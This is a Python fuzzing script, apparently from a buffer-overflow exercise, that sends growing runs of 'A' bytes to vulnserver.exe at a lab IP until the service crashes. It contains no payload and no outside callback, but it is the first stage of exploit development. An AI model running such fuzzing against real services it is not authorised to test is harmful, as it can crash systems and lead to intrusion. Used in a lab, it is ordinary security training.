import socket
import time

TARGET_IP = "10.10.4.64"   # CHANGE: IP of target running vulnserver.exe
TARGET_PORT = 9999

def send_payload(length):
    """Send length 'A' bytes and return True if server responded cleanly."""
    data = b"A" * length
    try:
        s = socket.socket()
        s.settimeout(3)
        s.connect((TARGET_IP, TARGET_PORT))
        s.sendall(data)
        # Try to read response; OK if we get something, crash if connection dies
        try:
            _ = s.recv(1024)
        except socket.timeout:
            pass
        s.close()
        return True
    except Exception as e:
        print(f"[!] Exception at length {length}: {e}")
        return False

def main():
    print("[*] FUZZING: increasing buffer size until server crashes...")
    length = 10
    step   = 10
    max_len = 512

    while length <= max_len:
        print(f"[*] Sending {length} bytes...")
        alive = send_payload(length)
        if not alive:
            print(f"[+] Possible crash detected around length: {length}")
            break
        length += step
        time.sleep(0.2)
    else:
        print("[-] No crash detected up to max_len.")

if __name__ == "__main__":
    main()
